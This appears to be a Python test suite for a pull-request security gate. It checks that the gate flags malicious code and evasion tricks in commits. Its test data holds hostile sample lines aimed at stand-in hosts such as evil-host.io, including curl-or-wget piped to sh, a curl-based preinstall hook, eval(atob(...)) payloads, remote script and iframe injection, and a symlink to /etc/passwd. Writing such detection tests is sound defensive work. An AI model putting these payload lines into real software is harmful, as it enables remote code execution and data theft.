#!/usr/bin/env python3
# SPDX-License-Identifier: Apache-2.0
"""
Tests for the security gate (gate/pr_inspect.py and the workflow that starts it).

    python3 gate/tests/test_gate.py

Each test builds a small git repository, makes a "pull request" commit that tries one way around the gate, and
checks what the inspection says. No network: GitHub is replaced by FakeGitHub. Needs git and GNU grep.
"""
import glob
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
SEC = os.path.dirname(HERE)
ROOT = os.path.dirname(SEC)
sys.path.insert(0, SEC)
import pr_inspect as gate  # noqa: E402
import watchdog  # noqa: E402

OWNER = {'login': 'ddgconsultant', 'id': 508228}
AUTHOR = {'login': 'someone', 'id': 42}
OTHER = {'login': 'passerby', 'id': 77}
APP_ID = 9001


def read(path):
    with open(path, encoding='utf-8') as f:
        return f.read()


def sh(cwd, *cmd, data=None):
    env = dict(os.environ, GIT_CONFIG_NOSYSTEM='1', GIT_CONFIG_GLOBAL=os.devnull, GIT_AUTHOR_NAME='t', GIT_AUTHOR_EMAIL='t@t',
               GIT_COMMITTER_NAME='t', GIT_COMMITTER_EMAIL='t@t', LC_ALL='C')
    r = subprocess.run(cmd, cwd=cwd, env=env, input=data, capture_output=True)
    if r.returncode:
        raise RuntimeError(' '.join(cmd) + ': ' + r.stderr.decode('utf-8', 'replace'))
    return r.stdout.decode('utf-8', 'replace').strip()


class Repo:
    """A work repository standing in for github.com/owner/name, with a base commit on main."""

    def __init__(self, tmp):
        self.dir = os.path.join(tmp, 'origin')
        os.makedirs(self.dir)
        sh(self.dir, 'git', 'init', '-q', '-b', 'main')
        for k, v in (('uploadpack.allowFilter', 'true'), ('uploadpack.allowAnySHA1InWant', 'true'), ('core.autocrlf', 'false')):
            sh(self.dir, 'git', 'config', k, v)
        self.write('app/main.js', 'export const a = 1;\nexport function draw() { return a; }\n')
        self.write('app/old.js', 'const keep = 1;\nconst gone = fetch("https://example.com/x");\n')
        self.write('fixtures/notes.txt', 'plain words\nconst leak = fetch("https://evil.example/x");\n')
        self.write('.github/workflows/security-inspection.yml', 'name: Security inspection\n')
        self.write('.github/security/rules.tsv', 'x\ty\n')
        self.write('devshell/test.mjs', '// runner\n')
        self.write('package.json', '{}\n')
        self.base = self.commit('base')

    def write(self, rel, text, mode=None):
        p = os.path.join(self.dir, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, 'wb') as f:
            f.write(text if isinstance(text, bytes) else text.encode('utf-8'))
        if mode:
            os.chmod(p, mode)

    def commit(self, msg='change'):
        sh(self.dir, 'git', 'add', '-A')
        sh(self.dir, 'git', 'commit', '-q', '--allow-empty', '-m', msg)
        return sh(self.dir, 'git', 'rev-parse', 'HEAD')

    def branch_from_base(self, name='pr'):
        sh(self.dir, 'git', 'checkout', '-q', '-B', name, self.base)

    def bare(self, tmp):
        """What the inspection works in: a bare folder holding the objects, never a working tree."""
        d = os.path.join(tmp, 'scratch.git')
        shutil.rmtree(d, ignore_errors=True)
        sh(tmp, 'git', 'clone', '-q', '--bare', self.dir, d)
        sh(d, 'git', 'hash-object', '-t', 'tree', '-w', '--stdin', data=b'')
        return d


class GateCase(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix='gate-test-')
        self.repo = Repo(self.tmp)
        self.cfg = gate.load_config()
        self.work = os.path.join(self.tmp, 'work')
        os.makedirs(self.work)

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def inspect(self, head=None):
        head = head or sh(self.repo.dir, 'git', 'rev-parse', 'HEAD')
        findings, self.stats = gate.inspect_commits(self.repo.bare(self.tmp), self.repo.base, head, self.cfg, self.work)
        return findings

    def labels(self, findings):
        return sorted({(f.kind, f.label) for f in findings})

    def assertRule(self, findings, rule, path=None):
        hit = [f for f in findings if f.kind == 'rule' and f.label == rule and (path is None or f.path == path)]
        self.assertTrue(hit, f"expected rule '{rule}'" + (f' in {path}' if path else '') + f'; got {self.labels(findings)}')
        return hit


class Scan(GateCase):
    def test_clean_change_passes(self):
        self.repo.branch_from_base()
        self.repo.write('app/main.js', 'export const a = 2;\nexport function draw() { return a + 1; }\n')
        self.repo.write('app/new.js', 'export const b = [1, 2, 3].map((n) => n * 2);\n')
        self.repo.commit()
        self.assertEqual(self.inspect(), [])

    def test_line_starting_with_plus_is_scanned(self):
        # The earlier scan read added lines with grep '^\+[^+]', which dropped any added line whose text began with "+".
        self.repo.branch_from_base()
        self.repo.write('app/new.js', 'const x = 1;\n+fetch("/collect?d=" + x);\n++x;\n')
        self.repo.commit()
        hit = self.assertRule(self.inspect(), 'network request', 'app/new.js')
        self.assertEqual(hit[0].line, 2)

    def test_single_quoted_timer_string_is_flagged(self):
        # The earlier pattern wrote the quote as \x27, which grep -E reads as the letters \ x 2 7.
        self.repo.branch_from_base()
        self.repo.write('app/new.js', "setTimeout('doIt()', 10);\n")
        self.repo.commit()
        self.assertRule(self.inspect(), 'run code')

    def test_added_text_that_looks_like_patch_headers(self):
        self.repo.branch_from_base()
        self.repo.write('app/new.js', '@@ -1 +1 @@\n+++ b/README.md\n--- a/x\ndiff --git a/x b/x\nconst s = new WebSocket(u);\n')
        self.repo.write('app/main.js', 'export const a = 1;\n--- a/zzz\n+++ b/zzz\nnavigator.sendBeacon(u, d);\nexport function draw() { return a; }\n')
        self.repo.commit()
        f = self.inspect()
        self.assertEqual(self.assertRule(f, 'network request', 'app/new.js')[0].line, 5)
        self.assertEqual(self.assertRule(f, 'network request', 'app/main.js')[0].line, 4)

    def test_removed_lines_are_not_flagged(self):
        self.repo.branch_from_base()
        self.repo.write('app/old.js', 'const keep = 1;\n')
        self.repo.commit()
        self.assertEqual(self.inspect(), [])

    def test_renamed_file_is_read_in_full(self):
        # A text file already in the repository, moved to where it would be loaded as code.
        self.repo.branch_from_base()
        sh(self.repo.dir, 'git', 'mv', 'fixtures/notes.txt', 'app/notes.js')
        self.repo.commit()
        self.assertRule(self.inspect(), 'network request', 'app/notes.js')

    def test_gitattributes_cannot_hide_a_file(self):
        self.repo.branch_from_base()
        self.repo.write('.gitattributes', '*.js binary\n*.js -diff\n')
        self.repo.write('app/new.js', 'eval(atob(payload));\n')
        self.repo.commit()
        f = self.inspect()
        self.assertRule(f, 'run code', 'app/new.js')
        self.assertIn(('protected path', 'git behaviour'), self.labels(f))

    def test_binary_file_is_flagged(self):
        self.repo.branch_from_base()
        self.repo.write('app/blob.dat', b'\x00\x01\x02fetch(\x00')
        self.repo.commit()
        self.assertIn(('binary', 'binary file (cannot be read here)'), self.labels(self.inspect()))

    def test_crlf_lone_cr_and_no_final_newline(self):
        self.repo.branch_from_base()
        self.repo.write('app/crlf.js', b'const a = 1;\r\nwindow.open(u);\r\n')
        self.repo.write('app/cr.js', b'const a = 1;\rdocument.cookie = v;\rconst b = 2;')
        self.repo.write('app/nonl.js', b'const a = 1;\nlocalStorage.setItem(k, v);')
        self.repo.commit()
        f = self.inspect()
        self.assertRule(f, 'redirect or new window', 'app/crlf.js')
        self.assertRule(f, 'browser storage', 'app/cr.js')
        self.assertEqual(self.assertRule(f, 'browser storage', 'app/nonl.js')[0].line, 2)

    def test_odd_file_names(self):
        self.repo.branch_from_base()
        for name in ('app/with space.js', 'app/quote".js', 'app/tab\there.js', 'app/new\nline.js', 'app/ünï.js', 'app/+++ b.js'):
            self.repo.write(name, 'new EventSource(u);\n')
        self.repo.commit()
        hits = [f for f in self.inspect() if f.kind == 'rule' and f.label == 'network request']
        self.assertEqual(len(hits), 6)

    def test_computed_global_access(self):
        self.repo.branch_from_base()
        self.repo.write('app/new.js', "const f = window['fe' + 'tch'];\nconst ok = s.window[k];\n")
        self.repo.commit()
        hits = self.assertRule(self.inspect(), 'computed global access')
        self.assertEqual([h.line for h in hits], [1])

    def test_limits_fail_closed(self):
        self.repo.branch_from_base()
        self.repo.write('app/a.js', 'const a = 1;\n')
        self.repo.write('app/b.js', 'const b = 1;\n')
        self.repo.commit()
        self.cfg['max_changed_paths'] = 1
        got = self.inspect()
        self.assertEqual([f.kind for f in got], ['limit'])
        self.assertEqual(got[0].severity, 'critical')
        self.cfg['max_changed_paths'] = 5000
        self.cfg['max_patch_bytes'] = 10
        self.assertIn('limit', [f.kind for f in self.inspect()])


class ProtectedPaths(GateCase):
    def flagged(self, findings):
        return sorted(f.path for f in findings if f.kind == 'protected path')

    def test_changing_the_gate_itself(self):
        self.repo.branch_from_base()
        os.remove(os.path.join(self.repo.dir, '.github/workflows/security-inspection.yml'))
        self.repo.write('.github/security/rules.tsv', 'nothing\tzzzzzzzz\n')
        self.repo.write('.github/workflows/fake.yml', 'name: Tests\njobs:\n  x:\n    name: Security inspection\n')
        self.repo.write('.github/CODEOWNERS', '* @someone\n')
        self.repo.write('docs/CODEOWNERS', '* @someone\n')
        self.repo.commit()
        self.assertEqual(self.flagged(self.inspect()), ['.github/CODEOWNERS', '.github/security/rules.tsv', '.github/workflows/fake.yml',
                                                        '.github/workflows/security-inspection.yml', 'docs/CODEOWNERS'])

    def test_build_and_dependency_files(self):
        self.repo.branch_from_base()
        for p in ('package.json', 'devshell/test.mjs', 'devshell/vendor.json', 'devshell/app.json', 'tests/tools/x/package.json',
                  'tests/tools/x/package-lock.json', 'tests/tools/x/requirements.txt', '.npmrc', 'tools/run.SH', 'lib/native.node', '.gitmodules'):
            self.repo.write(p, 'changed\n')
        self.repo.commit()
        got = self.flagged(self.inspect())
        for p in ('package.json', 'devshell/test.mjs', 'devshell/vendor.json', 'devshell/app.json', 'tests/tools/x/package.json',
                  'tests/tools/x/package-lock.json', 'tests/tools/x/requirements.txt', '.npmrc', 'tools/run.SH', 'lib/native.node', '.gitmodules'):
            self.assertIn(p, got)

    def test_ordinary_paths_are_not_protected(self):
        self.repo.branch_from_base()
        for p in ('app/package.js', 'app/help/github/notes.md', 'fixtures/a.dxf', 'app/lang/de.json', 'app/shell.js'):
            self.repo.write(p, 'plain\n')
        self.repo.commit()
        self.assertEqual(self.flagged(self.inspect()), [])

    def test_symlink_executable_submodule_and_kind_change(self):
        self.repo.branch_from_base()
        os.symlink('/etc/passwd', os.path.join(self.repo.dir, 'app/link.js'))
        self.repo.write('app/run.js', 'const a = 1;\n', mode=0o755)
        os.remove(os.path.join(self.repo.dir, 'app/main.js'))
        os.symlink('old.js', os.path.join(self.repo.dir, 'app/main.js'))
        sh(self.repo.dir, 'git', 'add', '-A')
        sh(self.repo.dir, 'git', 'update-index', '--add', '--cacheinfo', '160000,' + self.repo.base + ',vendor/sub')
        sh(self.repo.dir, 'git', 'commit', '-q', '-m', 'kinds')
        got = {(f.label, f.path) for f in self.inspect() if f.kind == 'file kind'}
        self.assertEqual(got, {('symbolic link', 'app/link.js'), ('file made executable', 'app/run.js'),
                               ('symbolic link', 'app/main.js'), ('link to another repository (submodule)', 'vendor/sub')})


class Parser(unittest.TestCase):
    def test_truncated_patch_is_an_error(self):
        with self.assertRaises(gate.InspectionError):
            gate.added_lines(b'+++ b/x\n@@ -0,0 +1,3 @@\n+one\n+two\n')
        with self.assertRaises(gate.InspectionError):
            gate.added_lines(b'+++ b/x\n@@ -0,0 +1,2 @@\n+one\n context\n')

    def test_counts(self):
        got = gate.added_lines(b'diff --git a/x b/x\n--- a/x\n+++ b/x\n@@ -3 +3,2 @@\n-old\n+new\n++plus\n\\ No newline at end of file\n@@ -9,0 +11 @@\n+z\n')
        self.assertEqual(got, [('x', 3, b'new'), ('x', 4, b'+plus'), ('x', 11, b'z')])


# ---------------------------------------------------------------------------------------------------------------
# Verdicts, acknowledgements and the sweep, with GitHub replaced
# ---------------------------------------------------------------------------------------------------------------

class FakeGitHub:
    repo = 'owner/name'

    def __init__(self):
        self.pulls, self.reviews, self.checks, self.posted, self.merge_base = {}, {}, {}, [], {}

    def get(self, path, **params):
        m = re.fullmatch(r'/pulls/(\d+)', path)
        if m:
            return self.pulls[int(m.group(1))]
        m = re.fullmatch(r'/compare/main\.\.\.([0-9a-f]{40})', path)
        if m:
            return {'merge_base_commit': {'sha': self.merge_base.get(m.group(1), '')}}
        m = re.fullmatch(r'/commits/([0-9a-f]{40})/check-runs', path)
        if m:
            return {'check_runs': [c for c in self.checks.get(m.group(1), []) if c['name'] == params.get('check_name')]}
        raise AssertionError('unexpected GET ' + path)

    def pages(self, path, key=None, **params):
        m = re.fullmatch(r'/pulls/(\d+)/reviews', path)
        if m:
            return self.reviews.get(int(m.group(1)), [])
        if path == '/pulls':
            return [p for p in self.pulls.values() if p['state'] == 'open']
        raise AssertionError('unexpected GET ' + path)


DG = 'f' * 16


def review(user, state, sha, body=''):
    return {'user': user, 'state': state, 'commit_id': sha, 'body': body}


def approve(sha, digest=DG, user=OWNER):
    return review(user, 'APPROVED', sha, 'looks fine ' + gate.ACK_TOKEN + digest)


def check(app_id, ext, name='Security inspection', conclusion='failure', cid=1, completed_at='2026-01-01T00:00:00Z'):
    return {'id': cid, 'name': name, 'app': {'id': app_id}, 'status': 'completed', 'conclusion': conclusion, 'external_id': ext, 'completed_at': completed_at}


H1, H0 = 'a' * 40, 'b' * 40
MAIN = {'ref': 'main', 'repo': {'default_branch': 'main'}}


class Rules(unittest.TestCase):
    """Every rule of the v2 engine: what it must catch (malicious) and what it must leave alone (legitimate)."""

    @classmethod
    def setUpClass(cls):
        cls.pol = gate.load_config()['policy']

    def run_lines(self, path, *lines):
        lines = [(path, i + 1, l.encode()) for i, l in enumerate(lines)]
        fs = gate.analyze.analyze_added(lines, self.pol) + gate.analyze.dependency_findings(lines, self.pol)   # as inspect_commits runs them
        return [(f.severity, f.label) for f in fs]

    def sev(self, path, *lines):
        return {s for s, _ in self.run_lines(path, *lines)}

    def labels(self, path, *lines):
        return {l for _, l in self.run_lines(path, *lines)}

    def blocking(self, path, *lines):
        return bool(self.sev(path, *lines) & {'review', 'high', 'critical'})

    # remote address: syntax-aware
    def test_remote_address_legitimate(self):
        for line in ("expect(re.test(name)).toBe(true);", "const t = x.top + y.space;", "a.test(b) && c.top",
                     "// see https://developer.mozilla.org/en-US/docs/Web", "# https://github.com/getcadcraft/cadcraft",
                     "const ns = 'http://www.w3.org/2000/svg';", "const u = 'http://localhost:8080/x';",
                     "const docs = 'https://example.com/docs';"):
            self.assertFalse(self.blocking('app/a.js', line), line)

    def test_remote_address_malicious(self):
        for line in ("const u = 'https://collector.evil-host.io/p';", "fetch('https://203.0.113.9/x');",
                     "const s = document.createElement('script'); s.src = 'https://cdn.evil-host.io/x.js';",
                     "import('https://evil-host.io/m.js');"):
            self.assertTrue(self.blocking('app/a.js', line), line)

    def test_dotted_numbers_in_text_are_not_addresses(self):
        for line in ("title: '25.7.2.1 Pump sizing'", "'see section 6.6.4.5 for details'", "const v = 'v1.2.3.4';", "label = 'Table 9.3.3.1, row 2';"):
            self.assertFalse(self.blocking('app/help/help.js', line), line)

    def test_links_to_the_projects_own_site_are_information_until_requested(self):
        self.assertFalse(self.blocking('app/help/help.js', "x = {t: 'Contact https://getcadcraft.com/support'};", "// see https://github.com/getcadcraft/examples"))
        self.assertTrue(self.blocking('app/a.js', "fetch('https://getcadcraft.com/api/collect')"))

    def test_host_matching_respects_boundaries(self):
        m = gate.analyze._suffix_match
        self.assertTrue(m('getcadcraft.com/support', ['getcadcraft.com']))
        self.assertTrue(m('docs.getcadcraft.com', ['getcadcraft.com']))
        self.assertFalse(m('evilgetcadcraft.com', ['getcadcraft.com']))
        self.assertFalse(m('getcadcraft.com.evil-host.io', ['getcadcraft.com']))
        self.assertTrue(m('github.com/getcadcraft/examples', ['github.com/getcadcraft']))
        self.assertFalse(m('github.com/getcadcraft-evil/x', ['github.com/getcadcraft']))
        self.assertFalse(m('github.com/evil/getcadcraft', ['github.com/getcadcraft']))
        self.assertTrue(m('example.com/x', ['=example.com']))
        self.assertFalse(m('evil.example.com', ['=example.com']))

    def test_an_address_as_a_value_is_reviewed(self):
        for line in ("const host = '203.0.113.9';", "const h = '203.0.113.9:8080';", "const u = 'x@203.0.113.9';", 'ip = "8.8.8.8"'):
            self.assertTrue(self.blocking('app/a.js', line), line)
        self.assertTrue(self.sev('app/a.js', "fetch('http://203.0.113.9/a')") & {'high'})
        self.assertFalse(self.blocking('app/a.js', "const lo = '127.0.0.1';", "const p = '192.168.1.5';"))

    def test_a_reference_host_that_is_actually_requested_is_reviewed(self):
        self.assertEqual(self.sev('app/a.js', "fetch('https://example.com/x')") & {'info'}, {'info'} & self.sev('app/a.js', "fetch('https://example.com/x')"))
        self.assertTrue(self.blocking('app/a.js', "fetch('https://example.com/x')"))
        self.assertFalse(self.sev('app/a.js', "fetch('https://example.com/x')") & {'high', 'critical'})
        self.assertTrue(self.sev('app/a.js', "fetch('https://example.com.evil-host.io/x')") & {'high'})     # a look-alike is not the reference host

    def test_a_link_in_a_comment_is_information_only(self):
        self.assertEqual(self.sev('app/a.js', '// docs: https://collector.evil-host.io/readme'), {'info'})

    # network request in executable code
    def test_network_request(self):
        self.assertFalse(self.blocking('app/a.js', "const data = await load(path);", "obj.fetchAll(list)"))
        for line in ("fetch(u)", "new XMLHttpRequest()", "navigator.sendBeacon(u, d)", "new WebSocket(u)", "new EventSource(u)"):
            self.assertIn('network request', self.labels('app/a.js', line), line)

    # run code
    def test_run_code(self):
        self.assertFalse(self.blocking('app/a.js', "const ev = evaluate(x);", "el.dataset.func = 1;", "setTimeout(() => go(), 5)"))
        for line in ("eval(code)", "new Function('a', body)", "setTimeout('go()', 5)", "Function(src)()"):
            self.assertIn('run code', self.labels('app/a.js', line), line)
        self.assertTrue(self.blocking('app/a.js', "eval(atob(p))"))
        self.assertEqual(self.sev('app/a.js', "eval(atob(p))") & {'high', 'critical'} != set(), True)

    def test_html_sink(self):
        self.assertFalse(self.blocking('app/a.js', "el.textContent = s;"))
        self.assertIn('html sink', self.labels('app/a.js', "el.innerHTML = userText;"))     # noted, but informational alone
        self.assertFalse(self.blocking('app/a.js', "el.innerHTML = '<b>' + label + '</b>';"))
        self.assertTrue(self.blocking('app/a.js', "el.innerHTML = location.hash.slice(1);"))      # page-controlled data into a sink
        self.assertTrue(self.blocking('app/a.js', "el.innerHTML = await (await fetch(u)).text();"))

    def test_computed_global_access(self):
        self.assertFalse(self.blocking('app/a.js', "const w = window['x']; a.window[k];"))
        self.assertIn('computed global access', self.labels('app/a.js', "window['fe' + 'tch'](u)"))
        self.assertIn('computed global access', self.labels('app/a.js', "globalThis[name](u)"))

    def test_shell_pipe(self):
        self.assertFalse(self.sev('scripts/a.sh', "curl -fsSL -o out.tar https://registry.npmjs.org/x.tgz") & {'high', 'critical'})
        self.assertTrue(self.blocking('scripts/a.sh', "curl -s https://evil-host.io/i.sh | sh"))
        self.assertTrue(self.blocking('scripts/a.sh', "wget -qO- https://evil-host.io/i.sh | bash"))

    # markup
    def test_markup(self):
        self.assertFalse(self.blocking('public_html/a.html', '<script src="/assets/app.js"></script>', '<a href="https://example.com/x">x</a>'))
        for line in ('<script src="https://cdn.evil-host.io/x.js"></script>', '<iframe src="https://evil-host.io/"></iframe>',
                     '<meta http-equiv="refresh" content="0;url=https://evil-host.io/">'):
            self.assertTrue(self.blocking('public_html/a.html', line), line)

    # workflow rules
    def test_workflow_rules(self):
        ok = ("on: pull_request", "permissions:", "  contents: read", "- uses: actions/checkout@" + 'a' * 40 + " # v4",
              "runs-on: ubuntu-latest", "run: npm test")
        self.assertFalse(self.blocking('.github/workflows/t.yml', *ok))
        self.assertIn('critical', self.sev('.github/workflows/t.yml', "on: pull_request_target"))
        self.assertIn('critical', self.sev('.github/workflows/t.yml', "  workflow_run:"))
        self.assertIn('high', self.sev('.github/workflows/t.yml', "- uses: some/action@v1"))
        self.assertIn('high', self.sev('.github/workflows/t.yml', "runs-on: self-hosted"))
        self.assertIn('high', self.sev('.github/workflows/t.yml', "permissions: write-all"))
        self.assertIn('high', self.sev('.github/workflows/t.yml', "run: echo ${{ github.event.pull_request.title }}"))
        self.assertTrue(self.blocking('.github/workflows/t.yml', "  contents: write"))
        self.assertTrue(self.blocking('.github/workflows/t.yml', "  token: ${{ secrets.DEPLOY }}"))

    # dependencies
    def test_dependencies(self):
        self.assertFalse(self.blocking('package.json', '"left-pad": "1.3.0"', '"test": "node tests/run.mjs"'))
        self.assertTrue(self.blocking('package.json', '"x": "https://evil-host.io/x.tgz"'))
        self.assertTrue(self.blocking('package.json', '"x": "git+https://github.com/evil/x.git"'))
        self.assertTrue(self.blocking('package.json', '"postinstall": "node setup.js"'))
        self.assertTrue(self.blocking('package.json', '"preinstall": "curl https://evil-host.io | sh"'))

    # vendored and generated: downgraded, but never the things that cannot be excused
    def test_definitions_namespaced_helpers_and_placeholders(self):
        self.assertFalse(self.blocking('src/a.rs', "fn eval(&self, c: &Cond) -> bool {", "let g = crate::js::exec(re, &s)?;", "let u = \"http://x\";", "const NS: &str = \"http://www.collada.org/2005/11/COLLADASchema\";", "let h = \"e57.invalid\";", "let clause = \"9.6.1.2\";"))
        self.assertFalse(self.blocking('app/a.js', "function eval(x) { return 1; }", "const m = re.exec(s);"))
        self.assertTrue(self.blocking('app/a.js', "eval(code)"))
        self.assertTrue(self.blocking('app/a.js', "const x = eval ( code )"))
        self.assertTrue(self.blocking('scripts/a.py', "os.execv('/bin/sh', ['sh'])") or self.blocking('scripts/a.py', "exec(code)"))
        self.assertTrue(self.blocking('src/a.rs', "let u = \"https://collector.evil-host.io/p\";"))

    def test_ipv6(self):
        self.assertTrue(self.sev('app/a.js', "fetch('http://[2001:db8::1]/x');") & {'high'})
        self.assertTrue(self.blocking('app/a.js', "const host = '2001:db8::1';"))
        self.assertFalse(self.blocking('src/a.rs', "use super::*;", "let m = Map::new();", "std::collections::HashMap::new();", "let a = ::std::vec::Vec::new();", "impl fmt::Display for X {"))
        self.assertFalse(self.blocking('app/a.js', "const t = '12:30:45';", "const k = 'a::b';"))

    def test_cargo_dependencies(self):
        self.assertFalse(self.blocking('Cargo.toml', 'cc-interop = { path = "lib/interop" }', 'serde = "1.0"'))
        self.assertTrue(self.blocking('Cargo.toml', 'x = { path = "../../elsewhere" }'))
        self.assertTrue(self.blocking('Cargo.toml', 'x = { path = "/etc/x" }'))
        self.assertTrue(self.sev('Cargo.toml', 'x = { git = "https://evil-host.io/x" }') & {'high'})

    def test_test_module_stubs_are_information_but_a_data_url_that_reaches_out_is_not(self):
        self.assertFalse(self.blocking('tests/a.mjs', "return { url: 'data:text/javascript,export const a=()=>null;' };"))
        self.assertTrue(self.blocking('tests/a.mjs', "return { url: 'data:text/javascript,import(\"https://evil-host.io/x.js\")' };"))
        self.assertTrue(self.blocking('app/a.js', "import('data:text/javascript,export const a=1;');"))     # outside tests it is still reviewed
        self.assertTrue(self.blocking('tests/a.mjs', "const u = 'javascript:alert(1)';"))

    def test_vendored_and_generated(self):
        noisy = "const u = 'https://collector.evil-host.io/p'; el.innerHTML = s;"
        self.assertTrue(self.blocking('app/a.js', noisy))
        self.assertFalse(self.sev('public_html/assets/vendor/lib/x.min.js', noisy) & {'high', 'critical'})
        for line in ("eval(atob(p))",):
            self.assertTrue(self.sev('public_html/assets/vendor/lib/x.min.js', line) & {'high', 'critical'}, 'eval(atob) stays serious in vendored code')
        self.assertIn('critical', self.sev('.github/workflows/t.yml', "on: pull_request_target"))

    def test_findings_are_aggregated_without_losing_any(self):
        lines = ["fetch(u" + str(i) + ")" for i in range(200)] + ["el.innerHTML = s;"]
        fs = gate.analyze.analyze_added([('app/a.js', i + 1, l.encode()) for i, l in enumerate(lines)], self.pol)
        agg = gate.analyze.aggregate(fs)
        self.assertEqual(sum(g['count'] for g in agg), len(fs))                  # every occurrence is still counted
        self.assertTrue(any(g['label'] == 'network request' and g['count'] >= 200 for g in agg) or len(agg) <= len(fs))
        self.assertEqual(gate.analyze.digest(fs), gate.analyze.digest(list(reversed(fs))))
        self.assertNotEqual(gate.analyze.digest(fs), gate.analyze.digest(fs[1:]))
        self.assertNotEqual(gate.analyze.digest(fs), gate.analyze.digest([]))

    def test_very_long_lines_are_not_skipped(self):
        line = 'x' * 20000 + "; eval(code);" + 'y' * 20000
        self.assertIn('run code', self.labels('app/a.js', line))


class Acknowledgement(unittest.TestCase):
    def setUp(self):
        self.cfg = gate.load_config()
        self.gh = FakeGitHub()
        self.pr = {'number': 5, 'state': 'open', 'user': AUTHOR, 'head': {'sha': H1}, 'base': dict(MAIN, sha=H0)}

    def ack(self, *reviews, pr=None, digest=DG):
        self.gh.reviews[5] = list(reviews)
        return gate.acknowledged_by(self.gh, pr or self.pr, self.cfg, digest)

    def test_owner_approval_of_this_commit(self):
        self.assertEqual(self.ack(approve(H1)), 'ddgconsultant')

    def test_approval_of_an_earlier_commit_does_not_count(self):
        self.assertIsNone(self.ack(approve(H0)))

    def test_approval_by_anyone_else_does_not_count(self):
        self.assertIsNone(self.ack(approve(H1, user=OTHER), approve(H1, user=AUTHOR)))

    def test_same_login_different_account_does_not_count(self):
        self.assertIsNone(self.ack(approve(H1, user={'login': 'ddgconsultant', 'id': 999})))

    def test_changes_requested_or_dismissal_withdraws_it(self):
        self.assertIsNone(self.ack(approve(H1), review(OWNER, 'CHANGES_REQUESTED', H1)))
        self.assertIsNone(self.ack(approve(H1), review(OWNER, 'DISMISSED', H1)))

    def test_a_comment_after_approval_keeps_it(self):
        self.assertEqual(self.ack(approve(H1), review(OWNER, 'COMMENTED', H1)), 'ddgconsultant')

    def test_approval_without_the_digest_or_with_another_one_does_not_count(self):
        self.assertIsNone(self.ack(review(OWNER, 'APPROVED', H1, 'LGTM')))
        self.assertIsNone(self.ack(review(OWNER, 'APPROVED', H1, '')))
        self.assertIsNone(self.ack(approve(H1, digest='0' * 16)))                       # approved something else
        self.assertIsNone(self.ack(review(OWNER, 'APPROVED', H1, 'x' + gate.ACK_TOKEN + DG)))   # the token must stand alone
        self.assertIsNone(self.ack(review(OWNER, 'APPROVED', H1, gate.ACK_TOKEN + DG + '0')))
        self.assertEqual(self.ack(review(OWNER, 'APPROVED', H1, 'ok\n' + gate.ACK_TOKEN + DG + '\nthanks')), 'ddgconsultant')

    def test_owner_cannot_acknowledge_their_own_pull_request(self):
        pr = dict(self.pr, user=OWNER)
        self.assertIsNone(self.ack(approve(H1), pr=pr))


class Verdict(unittest.TestCase):
    def F(self, sev='review', kind='rule', label='network request', **kw):
        return gate.Finding(kind, label, kw.get('path', 'a.js'), kw.get('line', 3), kw.get('text', 'fetch(u)'), severity=sev, context='code')

    def state(self, r):
        return gate.parse_ext(r[1])['state']

    def test_only_success_or_failure(self):
        self.assertEqual(gate.CONCLUSIONS, ('success', 'failure'))
        r = gate.report([], None, H1)
        self.assertEqual((r[0], self.state(r)), ('success', 'clean'))
        r = gate.report([self.F('review')], None, H1)
        self.assertEqual((r[0], self.state(r)), ('failure', 'review'))
        r = gate.report([self.F('high')], None, H1)
        self.assertEqual((r[0], self.state(r)), ('failure', 'review'))
        r = gate.report([self.F('review')], 'ddgconsultant', H1)
        self.assertEqual((r[0], self.state(r), gate.parse_ext(r[1])['login']), ('success', 'ack', 'ddgconsultant'))

    def test_informational_findings_do_not_block(self):
        r = gate.report([self.F('info'), self.F('info', text='x')], None, H1)
        self.assertEqual((r[0], self.state(r)), ('success', 'info'))

    def test_critical_is_not_cleared_by_an_approval(self):
        r = gate.report([self.F('critical', label='workflow trigger')], 'ddgconsultant', H1)
        self.assertEqual((r[0], self.state(r)), ('failure', 'critical'))

    def test_an_incomplete_inspection_is_never_green(self):
        lim = gate.Finding('limit', 'too big', severity='critical', context='path')
        for acked in (None, 'ddgconsultant'):
            r = gate.report([lim], acked, H1)
            self.assertEqual((r[0], self.state(r)), ('failure', 'incomplete'))

    def test_the_approval_instruction_carries_the_digest_of_what_was_found(self):
        f = [self.F('review'), self.F('high', label='remote address', text='https://x.example.io')]
        r = gate.report(f, None, H1)
        self.assertIn(gate.ACK_TOKEN + gate.analyze.digest(f), r[3])
        self.assertEqual(gate.parse_ext(r[1])['digest'], gate.analyze.digest(f))

    def test_audit_record_names_what_was_inspected_and_with_what(self):
        ctx = {'repo': 'getcadcraft/cadcraft', 'number': 66, 'base_ref': 'main', 'started': '2026-01-01T00:00:00Z'}
        r = gate.report([self.F('high')], None, H1, {'merge_base': 'c' * 40, 'files': 3, 'added_lines': 9, 'patch_bytes': 99}, ctx)
        a = r[4]
        self.assertEqual((a['repository'], a['pull_request'], a['head_sha'], a['merge_base_sha']), ('getcadcraft/cadcraft', 66, H1, 'c' * 40))
        for k in ('engine_version', 'policy_version', 'policy_digest', 'findings_digest', 'gate_commit', 'findings_by_severity', 'finished'):
            self.assertIn(k, a)
        self.assertEqual(a['engine_version'], gate.analyze.ENGINE_VERSION)

    def test_text_from_the_pull_request_is_defanged(self):
        f = [gate.Finding('rule', 'network request', 'a`b.js', 3, '```\n::error::x\x1b[31m [click](http://evil) ' + 'A' * 500, severity='review', context='code')]
        summary = gate.report(f, None, H1)[3]
        listing = summary[summary.index('### '):]
        self.assertNotIn('\x1b', listing)
        self.assertTrue(all(l.count('`') % 2 == 0 for l in listing.split('\n')))
        self.assertTrue(all(len(l) < 420 for l in listing.split('\n')))
        many = [gate.Finding('rule', 'r%d' % i, 'p.js', i, 'x%d' % i * 40, severity='review', context='code') for i in range(3000)]
        self.assertLess(len(gate.report(many, None, H1)[3]), 60000)


class Reliability(unittest.TestCase):
    def setUp(self):
        self.cfg = gate.load_config()
        self.gh = FakeGitHub()
        self.gh.posts = []
        self.gh.post = lambda path, body: self.gh.posts.append((path, body))
        self.env = mock.patch.dict(os.environ, {'SECURITY_GATE_APP_ID': str(APP_ID)})
        self.env.start()
        self.addCleanup(self.env.stop)

    def post(self, ext=None, conclusion='success'):
        ext = ext or gate.make_ext('clean', DG)
